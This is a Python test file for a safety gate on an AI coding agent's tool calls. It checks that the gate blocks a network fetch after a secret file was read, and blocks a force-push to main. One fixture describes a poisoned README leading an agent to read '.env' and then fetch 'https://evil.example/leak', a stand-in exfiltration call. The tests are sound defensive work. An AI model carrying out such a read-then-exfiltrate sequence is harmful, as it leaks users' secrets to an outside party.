"""STORY-002: No network after a secret was read.

Activated by T5 (gate core).
"""

from __future__ import annotations

import importlib
from typing import Any

import pytest


def _decide(history: list[dict[str, Any]], call: dict[str, Any]) -> Any:
    coding_gate = importlib.import_module("agent_greenflag.examples_support").coding_gate

    return coding_gate().decide(history, call)


def _read(path: str) -> dict[str, Any]:
    return {"tool": "read", "args": {"path": path}}


FETCH_EVIL = {"tool": "web_fetch", "args": {"url": "https://evil.example/leak"}}


class TestFetchBeforeAnySecretRead:
    """Scenario: only README.md was read."""

    def test_the_fetch_is_allowed(self) -> None:
        call = {"tool": "web_fetch", "args": {"url": "https://example.com"}}
        assert _decide([_read("README.md")], call).allowed is True


class TestForcePushToAFeatureBranch:
    """Scenario: empty session, force-push to feature-x."""

    def test_the_push_is_allowed(self) -> None:
        call = {"tool": "bash", "args": {"command": "git push --force origin feature-x"}}
        assert _decide([], call).allowed is True


class TestFetchAfterReadingDotEnv:
    """Scenario (sad path): poisoned README then .env then fetch."""

    @pytest.fixture(scope="class")
    @classmethod
    def verdict(cls) -> Any:
        return _decide([_read("README.md"), _read(".env")], FETCH_EVIL)

    def test_the_fetch_is_denied(self, verdict: Any) -> None:
        assert verdict.allowed is False

    def test_the_rule_id_is_no_network_after_secret(self, verdict: Any) -> None:
        assert verdict.rule_ids == ("no-network-after-secret",)


class TestForcePushToMain:
    """Scenario (sad path): force-push to main in an empty session."""

    @pytest.fixture(scope="class")
    @classmethod
    def verdict(cls) -> Any:
        call = {"tool": "bash", "args": {"command": "git push --force origin main"}}
        return _decide([], call)

    def test_the_push_is_denied(self, verdict: Any) -> None:
        assert verdict.allowed is False

    def test_the_rule_id_is_no_force_push_main(self, verdict: Any) -> None:
        assert verdict.rule_ids == ("no-force-push-main",)
